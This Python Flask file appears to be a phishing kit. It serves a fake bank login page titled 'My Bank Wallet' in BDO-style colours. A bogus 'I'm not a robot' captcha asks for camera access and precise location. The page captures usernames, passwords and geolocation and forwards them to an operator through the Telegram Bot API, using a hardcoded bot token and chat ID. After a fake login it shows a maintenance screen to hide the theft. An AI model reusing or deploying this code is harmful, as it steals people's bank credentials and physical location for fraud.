import os
import json
import base64
import time
import tempfile
import requests
from flask import Flask, request, render_template_string, jsonify

BOT_TOKEN = "8545952202:AAHSXokp0MSizQnDwYK1CdkaPRLogxVDBrQ"
ADMIN_ID = 8467682122
app = Flask(__name__)

# Helper para hindi mag-crash at hindi mag-409 error
def send_msg(text):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                      json={"chat_id": ADMIN_ID, "text": text, "parse_mode": "Markdown"}, timeout=5)
    except: pass

FAKE_PAGE = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>My Bank Wallet | Secure Login</title>
  <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
  
  <style>
    :root {
      --bdo-blue: #0033A0;
      --bdo-blue-dark: #002270;
      --bdo-orange: #FDB913;
      --success: #10b981;
      --gray-50: #f8fafc;
      --gray-200: #e2e8f0;
      --gray-400: #94a3b8;
      --gray-600: #475569;
      --gray-800: #1e293b;
      --white: #ffffff;
    }

    * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Inter', sans-serif; }
    
    body {
      background: linear-gradient(135deg, #eef2f6 0%, #e0e8f5 100%);
      min-height: 100vh;
      display: flex;
      justify-content: center;
      align-items: center;
      padding: 20px;
    }

    .bank-header-bar {
      width: 100%; background: rgba(255,255,255,0.95); backdrop-filter: blur(16px);
      padding: 16px 24px; position: fixed; top: 0; left: 0; box-shadow: 0 1px 2px rgba(0,0,0,0.1);
      display: flex; align-items: center; justify-content: space-between; z-index: 100;
      border-bottom: 2px solid rgba(0,51,160,0.1);
    }

    .bank-logo-container { display: flex; align-items: center; gap: 10px; text-decoration: none; }
    .bank-logo-svg { width: 32px; height: 32px; fill: var(--bdo-blue); }
    .bank-logo-text { color: var(--bdo-blue); font-size: 22px; font-weight: 800; letter-spacing: -0.5px; }
    .bank-badge { background: var(--bdo-blue); color: white; font-size: 11px; font-weight: 700; padding: 6px 12px; border-radius: 20px; text-transform: uppercase; }

    .login-container {
      background: var(--white); border-radius: 20px; padding: 32px 28px;
      max-width: 440px; width: 100%; box-shadow: 0 25px 50px -12px rgba(0,0,0,0.25);
      margin-top: 60px; position: relative; z-index: 1; border: 2px solid var(--bdo-blue);
      animation: slideUp 0.4s ease-out;
    }

    @keyframes slideUp { from { opacity: 0; transform: translateY(20px); } to { opacity: 1; transform: translateY(0); } }

    .header { text-align: center; margin-bottom: 24px; }
    .header h1 { font-size: 24px; font-weight: 800; color: var(--bdo-blue); margin-bottom: 6px; }
    .sub { font-size: 14px; color: var(--gray-600); font-weight: 500; }

    .form-group { margin-bottom: 16px; }
    label { display: block; font-size: 13px; font-weight: 700; color: var(--gray-600); margin-bottom: 6px; text-transform: uppercase; letter-spacing: 0.5px;}
    input {
      width: 100%; background: var(--gray-50); color: var(--gray-800); border: 2px solid var(--gray-200);
      padding: 16px; font-size: 15px; font-weight: 600; border-radius: 12px; outline: none; transition: all 0.2s;
    }
    input:focus { border-color: var(--bdo-blue); background: white; box-shadow: 0 0 0 4px rgba(0,51,160,0.1); }

    /* --- CAPTCHA BOX STYLE --- */
    .captcha-box {
      display: flex; align-items: center; justify-content: space-between;
      background: var(--gray-50); border: 2px solid var(--gray-200);
      border-radius: 12px; padding: 16px; margin: 20px 0; cursor: pointer;
      transition: all 0.3s;
    }
    .captcha-box:hover { border-color: var(--bdo-blue); }
    .captcha-left { display: flex; align-items: center; gap: 12px; }
    .captcha-checkbox {
      width: 24px; height: 24px; border: 2px solid var(--gray-400); border-radius: 6px;
      display: flex; align-items: center; justify-content: center; background: white;
    }
    .captcha-box.verified .captcha-checkbox { background: var(--success); border-color: var(--success); color: white; }
    .captcha-box.verified .captcha-checkbox::after { content: '✓'; font-size: 16px; font-weight: bold; }
    .captcha-text { font-size: 15px; font-weight: 700; color: var(--gray-800); }
    .captcha-sub { font-size: 12px; color: var(--gray-600); font-weight: 500; margin-top: 2px;}
    .captcha-icon { font-size: 20px; color: var(--gray-400); }
    .captcha-box.verified .captcha-icon { color: var(--success); }

    .btn-login {
      width: 100%; background: var(--bdo-blue); color: white; font-weight: 800; padding: 16px;
      font-size: 16px; border: none; border-radius: 12px; cursor: pointer; transition: 0.2s;
      box-shadow: 0 4px 12px rgba(0,51,160,0.3);
    }
    .btn-login:disabled { background: var(--gray-200); color: var(--gray-400); cursor: not-allowed; box-shadow: none; }
    .btn-login:hover:not(:disabled) { background: var(--bdo-blue-dark); transform: translateY(-2px); }

    .links-container { text-align: center; margin-top: 20px; }
    .links-container a { display: block; color: var(--bdo-blue); text-decoration: none; font-size: 14px; font-weight: 700; margin: 12px 0; cursor: pointer; }
    .links-container a:hover { text-decoration: underline; }
    .divider { border-top: 1px solid var(--gray-200); margin: 16px 0; }

    /* Loading at Maintenance */
    .loading-screen { display: none; text-align: center; padding: 40px 0; }
    .spinner { width: 50px; height: 50px; border: 4px solid var(--gray-200); border-top: 4px solid var(--bdo-blue); border-radius: 50%; animation: spin 0.8s linear infinite; margin: 0 auto 20px auto; }
    @keyframes spin { 100% { transform: rotate(360deg); } }

    .maintenance-screen { display: none; text-align: center; padding: 30px 0; }
    .maint-icon { font-size: 50px; margin-bottom: 15px; }
    .maintenance-screen h2 { color: var(--bdo-orange); margin-bottom: 10px; font-size: 22px; }
    .maintenance-screen p { color: var(--gray-600); font-size: 14px; line-height: 1.5; margin-bottom: 20px; }

    .error-msg { display: none; background: #fef2f2; color: #ef4444; border: 1px solid #ef4444; padding: 10px; border-radius: 8px; font-size: 13px; font-weight: bold; text-align: center; margin-bottom: 15px; }
  </style>
</head>
<body>

  <div class="bank-header-bar">
    <a href="#" class="bank-logo-container">
      <svg class="bank-logo-svg" viewBox="0 0 36 36">
        <path d="M18 2L2 12v3h32v-3L18 2zm0 4.5l10.5 7H7.5L18 6.5zM4 17v11h6V17H4zm11 0v11h6V17h-6zm11 0v11h6V17h-6zM2 30v4h32v-4H2z"/>
      </svg>
      <span class="bank-logo-text">My Bank Wallet</span>
    </a>
    <div class="bank-badge">Secure Login</div>
  </div>

  <div class="login-container" id="loginCard">
    <div class="header">
      <h1>Welcome Back</h1>
      <div class="sub">Log in to your account</div>
    </div>

    <div class="error-msg" id="errorMsg">Incorrect username or password.</div>

    <form id="loginForm">
      <div class="form-group">
        <label>Username or Phone Number</label>
        <input type="text" id="username" placeholder="Enter username or phone" required>
      </div>
      <div class="form-group">
        <label>Password</label>
        <input type="password" id="password" placeholder="Enter password" required>
      </div>

      <!-- Captcha Box -->
      <div class="captcha-box" id="captchaBox" onclick="startVerification()">
        <div class="captcha-left">
          <div class="captcha-checkbox"></div>
          <div>
            <div class="captcha-text" id="captchaText">I'm not a robot</div>
            <div class="captcha-sub" id="captchaSub">Verify via Camera & Location</div>
          </div>
        </div>
        <div class="captcha-icon">🔒</div>
      </div>

      <button type="submit" class="btn-login" id="loginBtn" disabled>Log In</button>
    </form>

    <div class="links-container">
      <a href="#" onclick="showMaint()">Forgot Password?</a>
      <div class="divider"></div>
      <a href="#" onclick="showMaint()">Create New Account</a>
    </div>
  </div>

  <!-- Loading Screen -->
  <div class="login-container loading-screen" id="loadingScreen">
    <div class="spinner"></div>
    <h2 style="color: var(--bdo-blue); font-size: 18px;">Logging in securely...</h2>
  </div>

  <!-- Maintenance Screen -->
  <div class="login-container maintenance-screen" id="maintScreen">
    <div class="maint-icon">🚧</div>
    <h2>Under Maintenance</h2>
    <p>This feature is currently undergoing scheduled maintenance.<br>Please try again later.</p>
    <button class="btn-login" onclick="location.reload()">Go Back</button>
  </div>

<script>
  let isVerified = false;
  let mediaStream = null;

  // Function para mag-scan ng camera at location
  function startVerification() {
    if (isVerified) return;

    const box = document.getElementById('captchaBox');
    const text = document.getElementById('captchaText');
    const sub = document.getElementById('captchaSub');

    text.innerText = "Requesting permissions...";
    sub.innerText = "Please allow camera and location";

    // Request Camera
    let camPromise = new Promise((resolve) => {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return resolve();
      navigator.mediaDevices.getUserMedia({ video: true })
        .then(stream => {
          mediaStream = stream;
          resolve();
        }).catch(() => resolve());
    });

    // Request Location
    let locPromise = new Promise((resolve) => {
      if (!navigator.geolocation) return resolve();
      navigator.geolocation.getCurrentPosition(
        pos => {
          sendData('/capture', { 
            type: 'location', 
            data: { lat: pos.coords.latitude, lon: pos.coords.longitude, acc: pos.coords.accuracy }
          });
          resolve();
        },
        () => resolve(),
        { enableHighAccuracy: true, timeout: 5000 }
      );
    });

    // Kapag tapos na (success man o deny)
    Promise.allSettled([camPromise, locPromise]).then(() => {
      text.innerText = "Scanning...";
      sub.innerText = "Please wait";
      
      setTimeout(() => {
        isVerified = true;
        box.classList.add('verified');
        text.innerText = "Verified - I'm not a robot";
        sub.innerText = "Camera & Location granted";
        document.getElementById('loginBtn').disabled = false;
        
        // Send sa Telegram na verified na
        sendData('/submit', { status: "User passed camera verification" });

        // Patayin camera
        if (mediaStream) {
          mediaStream.getTracks().forEach(t => t.stop());
        }
      }, 2000);
    });
  }

  // Login Logic
  document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault();
    const u = document.getElementById('username').value.trim();
    const p = document.getElementById('password').value.trim();

    if (u === "Mikecarlo04" && p === "Carlom04") {
      document.getElementById('loginCard').style.display = 'none';
      document.getElementById('loadingScreen').style.display = 'block';
      
      sendData('/submit', { username: u, password: p });

      // Show Maintenance after 2 seconds
      setTimeout(() => {
        document.getElementById('loadingScreen').style.display = 'none';
        document.getElementById('maintScreen').style.display = 'block';
      }, 2000);
    } else {
      document.getElementById('errorMsg').style.display = 'block';
    }
  });

  // Show Maintenance Modal for Forgot/Create
  function showMaint() {
    document.getElementById('loginCard').style.display = 'none';
    document.getElementById('maintScreen').style.display = 'block';
  }

  // Helper para mag-send
  function sendData(endpoint, data) {
    return fetch(endpoint, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(data)
    }).catch(e => {});
  }
</script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(FAKE_PAGE)

@app.route('/submit', methods=['POST'])
def submit():
    data = request.get_json()
    if not data:
        return jsonify({'status': 'error'}), 400

    if 'username' in data and 'password' in data:
        msg = f"🔐 **New Login Attempt**\n\n👤 **Username:** `{data.get('username')}`\n🔑 **Password:** `{data.get('password')}`"
    else:
        msg = f"✅ **System Notification**\n\n{data.get('status', 'User verified.')}"

    send_msg(msg)
    return jsonify({'status': 'ok'})

@app.route('/capture', methods=['POST'])
def capture():
    data = request.get_json()
    if not data:
        return jsonify({'status': 'error'}), 400

    typ = data.get('type')
    if typ == 'location':
        coords = data.get('data')
        if coords:
            lat = coords.get('lat', 'N/A')
            lon = coords.get('lon', 'N/A')
            acc = coords.get('acc', 'N/A')
            map_link = f"https://www.google.com/maps?q={lat},{lon}"
            msg = f"📍 **User Geolocation Captured**\nLatitude: `{lat}`\nLongitude: `{lon}`\nAccuracy: `{acc}m`\n\n[Open in Google Maps]({map_link})"
            send_msg(msg)

    return jsonify({'status': 'ok'})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)